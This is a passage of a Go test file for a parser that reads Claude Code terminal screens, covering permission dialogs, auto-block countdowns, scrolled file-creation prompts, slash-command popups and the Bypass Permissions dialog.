	if p.Title != "Do you want to create review-findings.md?" || labels(p) != "1. Yes | 2. No" || p.pointer != 1 {
		t.Errorf("title=%q options=%q pointer=%d", p.Title, labels(p), p.pointer)
	}
	// Every row the screen shows, after a row saying its start is not shown.
	if !strings.HasPrefix(p.Body, "…\n160 - finding 0 stays open\n") || !strings.HasSuffix(p.Body, "197 - finding 37 stays open") {
		t.Errorf("body = %q", p.Body)
	}
	// The question names the file, which a view-only card does not show.
	if v := viewPrompt(sc); v == nil || v.Title != "" || v.Kind != "permission" || !v.Cut {
		t.Errorf("view card of a cut dialog = %+v", v)
	}
	if !p.Cut {
		t.Error("a dialog taller than the pane is not marked cut")
	}
	// Scrolled on, it is another dialog for a promptId.
	if other := readClaudeScreen("\r\n" + cutWriteScreen(38)); other.sig == sc.sig {
		t.Error("same signature for another screen")
	}

	t.Run("an edge above the search bound", func(t *testing.T) {
		s := strings.Repeat("─", 40) + "\n Create file\n" + cutWriteScreen(claudeMaxDialogRows+2)
		if sc := readClaudeScreen(s); sc.prompt != nil {
			t.Errorf("%+v", sc.prompt)
		}
	})
	t.Run("no question above the options", func(t *testing.T) {
		s := strings.Replace(cutWriteScreen(5), "?", ".", 1)
		if sc := readClaudeScreen(s); sc.prompt != nil {
			t.Errorf("%+v", sc.prompt)
		}
	})
	t.Run("a question of AskUserQuestion", func(t *testing.T) {
		s := " ☐ Size\n\n Which size do you want?\n\n ❯ 1. Small\n   2. Large\n   3. Type something.\n\n Enter to select · ↑/↓ to navigate · Esc to cancel\n"
		if sc := readClaudeScreen(s); sc.prompt != nil {
			t.Errorf("%+v", sc.prompt)
		}
	})
	t.Run("numbering not from 1", func(t *testing.T) {
		s := strings.Replace(strings.Replace(cutWriteScreen(5), "1. ", "3. ", 1), "2. ", "4. ", 1)
		if sc := readClaudeScreen(s); sc.prompt != nil {
			t.Errorf("%+v", sc.prompt)
		}
	})
}

func TestBlockCountdownIsNotPartOfTheDialog(t *testing.T) {
	b, err := os.ReadFile("testdata/claude/screens/2.1.286-permission-bash.txt")
	if err != nil {
		t.Fatal(err)
	}
	const question = "\x1b[39m Do you want to proceed?"
	if !strings.Contains(string(b), question) {
		t.Fatal("fixture changed")
	}
	countdown := func(rows string) string {
		return strings.Replace(string(b), question, "\x1b[38;5;220m"+rows+"\x1b[39m\n\n\n"+question, 1)
	}
	plain := readClaudeScreen(string(b))
	if plain.prompt == nil || plain.prompt.Kind != "permission" || plain.prompt.AutoBlock {
		t.Fatalf("%+v", plain)
	}
	first := readClaudeScreen(countdown(" ⚠ Claude Code will automatically block this request in 0:36, to avoid holding up an unattended session"))
	for _, rows := range []string{
		" ⚠ Claude Code will automatically block this request in 0:35, to avoid holding up an unattended session",
		" ⚠ Claude Code will automatically block this request in 0:34, to avoid holding up an unattended session",
		" ⚠️ Claude Code will automatically block this request in 1:00, to avoid holding up an unattended session",
		// Claude Code's other wording of the time.
		" ⚠ Claude Code will automatically block this request in about 35 seconds, to avoid holding up an unattended session",
		" ⚠ Claude Code will automatically block this request in about 1 second, to avoid holding up an unattended session",
		" ⚠ Claude Code will automatically block this request in about 2 minutes, to avoid holding up an unattended session",
		// A narrow pane wraps it.
		" ⚠ Claude Code will automatically block this request in 0:09, to\n avoid holding up an unattended\n session",
	} {
		sc := readClaudeScreen(countdown(rows))
		if sc.prompt == nil || sc.prompt.Kind != "permission" || !sc.prompt.AutoBlock {
			t.Fatalf("%q: %+v", rows, sc)
		}
		// The same dialog every second: a promptId stays answerable and the
		// card keeps its scroll.
		if sc.prompt.Body != plain.prompt.Body || sc.prompt.Title != plain.prompt.Title || labels(sc.prompt) != labels(plain.prompt) {
			t.Errorf("%q: body changed: %q", rows, sc.prompt.Body)
		}
		if !strings.Contains(rows, "\n") && sc.sig != first.sig {
			t.Errorf("%q: signature changed", rows)
		}
	}

	t.Run("the same words in the command are shown", func(t *testing.T) {
		row := "Claude Code will automatically block this request in 0:35, to avoid holding up an unattended session"
		s := strings.Replace(string(b), "\x1b[39m touch scratch-one.txt", "\x1b[39m touch scratch-one.txt\n "+row, 1)
		sc := readClaudeScreen(s)
		if sc.prompt == nil || !strings.Contains(sc.prompt.Body, row) || sc.sig == plain.sig || sc.prompt.AutoBlock {
			t.Errorf("%+v", sc.prompt)
		}
	})
	t.Run("not right above the question", func(t *testing.T) {
		rows := []screenLine{
			{text: " ⚠ Claude Code will automatically block this request in 0:35, to avoid holding up an unattended session"},
			{text: " echo hi"},
			{text: " Do you want to proceed?"},
			{text: " ❯ 1. Yes"},
		}
		if got, found := withoutBlockCountdown(rows); len(got) != len(rows) || found {
			t.Errorf("dropped: %+v", got)
		}
		rows[1] = screenLine{text: ""}
		rows[3] = screenLine{text: "   2. No"}
		if got, found := withoutBlockCountdown(rows); len(got) != len(rows) || found {
			t.Errorf("dropped above option 2: %+v", got)
		}
		rows[3] = screenLine{text: " ❯ 1. Yes"}
		if got, found := withoutBlockCountdown(rows); len(got) != 3 || !found {
			t.Errorf("kept: %+v", got)
		}
	})
}

// A rule of '─' at column 0 inside a cut dialog's text is taken for its top
// edge: the row under it, part of the file to write, is never the title a
// view-only card keeps.
func TestCutDialogColumnZeroRuleTitleHiddenFromView(t *testing.T) {
	rows := strings.SplitAfter(cutWriteScreen(20), "\r\n")
	inject := strings.Repeat("─", 12) + "\r\n SECRET-ROW-FROM-THE-FILE\r\n"
	sc := readClaudeScreen(strings.Join(rows[:5], "") + inject + strings.Join(rows[5:], ""))
	if sc.prompt == nil {
		t.Fatal("no prompt read")
	}
	v := viewPrompt(sc)
	if v == nil || v.Kind != "permission" {
		t.Fatalf("view card = %+v", v)
	}
	if strings.Contains(v.Title, "SECRET-ROW") {
		t.Errorf("view card title = %q", v.Title)
	}
	// The command or file may go on above that rule: the card counts as
	// cut, for the client as for a view-only one.
	if !sc.prompt.Cut || !v.Cut {
		t.Errorf("cut = %v, view cut = %v", sc.prompt.Cut, v.Cut)
	}
}

// A known header under the top edge stays the view card's title.
func TestDialogHeaderKeptForView(t *testing.T) {
	b, err := os.ReadFile("testdata/claude/screens/2.1.286-permission-bash.txt")
	if err != nil {
		t.Fatal(err)
	}
	sc := readClaudeScreen(string(b))
	if v := viewPrompt(sc); v == nil || v.Title != "Bash command" {
		t.Errorf("view card = %+v", v)
	}
	// Read whole, from its edge to its footer.
	if sc.prompt.Cut {
		t.Error("a whole dialog read as cut")
	}
}

// A "/" popup taller than the statusline allowance: the box takes the typed
// command only when the popup points at that same command, since Enter runs
// the one under the pointer.
func TestReadClaudeScreenCommandPopup(t *testing.T) {
	rule := strings.Repeat("─", 60)
	screen := func(draft, pointed string) string {
		rows := []string{rule, "❯ " + draft, rule}
		for _, c := range []string{"/export", "/exit", "/extra-usage", "/context", "/next"} {
			mark := "  "
			if c == pointed {
				mark = "❯ "
			}
			rows = append(rows, "  "+mark+c+"                Some description", "                          wrapped onto a second row")
		}
		return strings.Join(rows, "\n")
	}
	tests := []struct {
		name, draft, pointed, input, want string
	}{
		{"pointer on the typed command", "/exit", "/exit", inputDraft, "/exit"},
		{"pointer on another command", "/ex", "/export", inputNone, ""},
		{"no pointer", "/exit", "", inputNone, ""},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			sc := readClaudeScreen(screen(tt.draft, tt.pointed))
			if sc.input != tt.input || sc.draft != tt.want {
				t.Errorf("input=%q draft=%q, want %q %q", sc.input, sc.draft, tt.input, tt.want)
			}
		})
	}
	// Popup rows with no box above their border, or with no border at all,
	// are no input box.
	popup := strings.SplitN(screen("/exit", "/exit"), "\n", 3)[2]
	for name, capture := range map[string]string{
		"no box above": "some output\n" + rule + "\n" + popup,
		"no border":    strings.SplitN(popup, "\n", 2)[1],
	} {
		t.Run(name, func(t *testing.T) {
			if sc := readClaudeScreen(capture); sc.input != inputNone {
				t.Errorf("input=%q draft=%q, want none", sc.input, sc.draft)
			}
		})
	}
}

// A single multiSelect question (2.1.339) is sent from its Submit row: known
// only with that row on screen, and which row the pointer is on.
func TestSingleMultiSelectSubmitRow(t *testing.T) {
	for name, on := range map[string]bool{
		"2.1.339-ask-multi-single":            false,
		"2.1.339-ask-multi-single-toggled":    false,
		"2.1.339-ask-multi-single-submit-row": true,
	} {
		p := readScreen(t, name).prompt
		if p == nil || !p.submitRow || p.onSubmitRow != on || len(p.Steps) != 0 {
			t.Errorf("%s = %+v", name, p)
		}
	}
	if p := readScreen(t, "2.1.339-ask-wizard-multi-tab").prompt; p == nil || p.submitRow {
		t.Errorf("a multiSelect tab moves on with Right alone: %+v", p)
	}
	// Without its Submit row (a pane too short to show it) it is left to the terminal.
	cut := strings.Replace(fixtureText(t, "2.1.339-ask-multi-single"), "Submit", "", 1)
	if p := readClaudeScreen(cut).prompt; p == nil || p.Kind != "unsupported" {
		t.Errorf("no Submit row = %+v", p)
	}
}

// The Bypass Permissions dialog is answered with the arrows, the pointer on
// "No, exit"; accepting grants, so the CLI never picks it (grantsChoice).
func TestClaudeBypassDialogGrants(t *testing.T) {
	for _, name := range []string{"2.1.346-bypass-120", "2.1.346-bypass-80", "2.1.346-bypass-50"} {
		p := readScreen(t, name).prompt
		if p == nil || !p.arrowSelect || p.pointer != 1 {
			t.Fatalf("%s: %+v", name, p)
		}
		if grantsChoice(*p, []byte("1")) || !grantsChoice(*p, []byte("2")) {
			t.Errorf("%s: options %+v", name, p.Options)
		}
	}
	// Another title over the same options is not that dialog.
	lines := parseScreen("WARNING: something else\n\n❯ No, exit\n  Yes, I accept")
	if p := claudeBypassDialog(lines); p != nil {
		t.Errorf("read %+v", p)
	}
}

// Claude Code 2.1.353: a file to create taller than the pane, its footer a
// hint of two modified keys pressed twice, and "↑ 97 more lines" between the
// options and the footer.
func TestReadClaudeScreenScrolledCreateDialog(t *testing.T) {
	sc := readScreen(t, "2.1.353-permission-create-scrolled")
	p := sc.prompt
	if p == nil {
		t.Fatal("no dialog")
	}
	var opts []string
	for _, o := range p.Options {
		opts = append(opts, strconv.Itoa(o.Index)+". "+o.Label+o.Detail)
	}
	if p.Kind != "permission" || p.Title != "Do you want to create review-notes.md?" || strings.Join(opts, " | ") != "1. Yes | 2. No" {
		t.Errorf("prompt = %s %q %v", p.Kind, p.Title, opts)
	}
	if !p.Cut || !strings.Contains(p.Body, "Should the default change?") {
		t.Errorf("cut = %v, body = %q", p.Cut, p.Body)
	}
}

// The "↑ N more lines" row under a dialog read from its top edge is not
// part of the last option, and says the card does not hold the text whole.
func TestReadClaudeScreenMoreLinesRow(t *testing.T) {
	b, err := os.ReadFile("testdata/claude/screens/2.1.286-permission-bash.txt")
	if err != nil {
		t.Fatal(err)
	}
	rows := strings.Split(strings.TrimRight(string(b), "\r\n"), "\n")
	last := len(rows) - 1
	for last > 0 && strings.TrimSpace(rows[last]) == "" {
		last--
	}
	with := append(append(append([]string{}, rows[:last]...), " ↑ 3 more lines"), rows[last:]...)
	p := readClaudeScreen(strings.Join(with, "\n")).prompt
	if p == nil || p.Kind != "permission" || p.Title != "Bash command" {
		t.Fatalf("prompt = %+v", p)
	}
	if n := p.Options[len(p.Options)-1]; n.Label != "No" || n.Detail != "" {
		t.Errorf("last option = %+v", n)
	}
	if !p.Cut {
		t.Error("a scrolled dialog read as whole")
	}
}

func TestIsLowerFooterHints(t *testing.T) {
	for footer, want := range map[string]bool{
		"tab to amend · ctrl+x ctrl+k twice to stop background agents · esc to cancel": true,
		"tab to amend · ctrl+x r to report unwanted prompt · esc to cancel":            true,
		"enter to confirm · esc to cancel":                                             true,
		"ctrl+x ctrl+k thrice to stop background agents · esc to cancel":               false,
		"see the docs for more to read · esc to cancel":                                false,
		"tab to amend · ctrl+x ctrl+k twice to stop background agents":                 false,
	} {
		if got := isLowerFooter(footer); got != want {
			t.Errorf("isLowerFooter(%q) = %v, want %v", footer, got, want)
		}
	}
}
